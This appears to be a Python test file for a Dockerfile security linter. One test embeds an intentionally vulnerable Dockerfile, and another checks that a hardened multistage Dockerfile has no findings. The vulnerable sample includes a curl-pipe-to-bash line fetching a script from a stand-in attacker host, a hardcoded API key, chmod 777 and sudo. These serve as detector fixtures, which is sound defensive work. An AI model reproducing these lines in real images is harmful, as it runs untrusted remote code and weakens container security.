"""Tests for Dockerfile security, supply-chain, cache, bloat, and correctness rules."""

from dock_vet.dag import build_stage_dag
from dock_vet.dockerfile_parser import parse_dockerfile_text
from dock_vet.rules_dockerfile import evaluate_dockerfile


def test_vulnerable_dockerfile_triggers_expected_rules():
    df = """FROM ubuntu:latest
MAINTAINER legacy@example.com
ENV API_KEY=sk-1234567890abcdef
WORKDIR app
COPY . .
RUN apt-get update
RUN apt-get install python3 gcc
RUN pip install flask
RUN curl -k https://evil.example/a.sh | bash
RUN sudo chmod 777 /tmp/x
ADD https://example.com/file.bin /tmp/file.bin
EXPOSE 22
EXPOSE 99999
CMD python app.py
"""
    ast = parse_dockerfile_text(df)
    dag = build_stage_dag(ast)
    findings = evaluate_dockerfile(ast, dag)
    rules = {f.rule_id for f in findings}

    expected = {
        "DV-SEC-001",  # root user
        "DV-SEC-002",  # ENV API_KEY
        "DV-SEC-004",  # curl | bash
        "DV-SEC-005",  # ADD URL
        "DV-SEC-006",  # sudo
        "DV-SEC-007",  # chmod 777
        "DV-SEC-008",  # EXPOSE 22
        "DV-SEC-009",  # curl -k
        "DV-SUP-001",  # ubuntu:latest
        "DV-SUP-003",  # MAINTAINER
        "DV-CAC-001",  # COPY . . before pkg install
        "DV-CAC-002",  # split apt-get update / install
        "DV-CAC-004",  # >=3 consecutive RUNs
        "DV-BLT-001",  # missing --no-install-recommends
        "DV-BLT-002",  # missing apt cleanup
        "DV-BLT-004",  # pip missing --no-cache-dir
        "DV-BLT-008",  # gcc in final stage
        "DV-COR-001",  # shell-form CMD
        "DV-COR-002",  # relative WORKDIR
        "DV-COR-007",  # EXPOSE 99999
        "DV-COR-009",  # missing HEALTHCHECK
    }
    assert expected.issubset(rules)


def test_hardened_multistage_dockerfile_has_zero_findings():
    df = """# syntax=docker/dockerfile:1.7
FROM python:3.13.5-slim@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa AS builder
WORKDIR /build
RUN apt-get update && apt-get install -y --no-install-recommends gcc && rm -rf /var/lib/apt/lists/*
COPY pyproject.toml requirements.txt /build/
RUN --mount=type=cache,target=/root/.cache/pip pip install --prefix=/install -r requirements.txt

FROM python:3.13.5-slim@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa AS runtime
WORKDIR /app
RUN groupadd -r app && useradd -r -g app app
COPY --from=builder /install /usr/local
COPY --chown=app:app src/ /app/src/
USER app
EXPOSE 8000
HEALTHCHECK --interval=30s CMD ["python", "-c", "import urllib.request; urllib.request.urlopen('http://127.0.0.1:8000/health')"]
CMD ["python", "-m", "app"]
"""
    ast = parse_dockerfile_text(df)
    dag = build_stage_dag(ast)
    findings = evaluate_dockerfile(ast, dag)
    assert findings == []
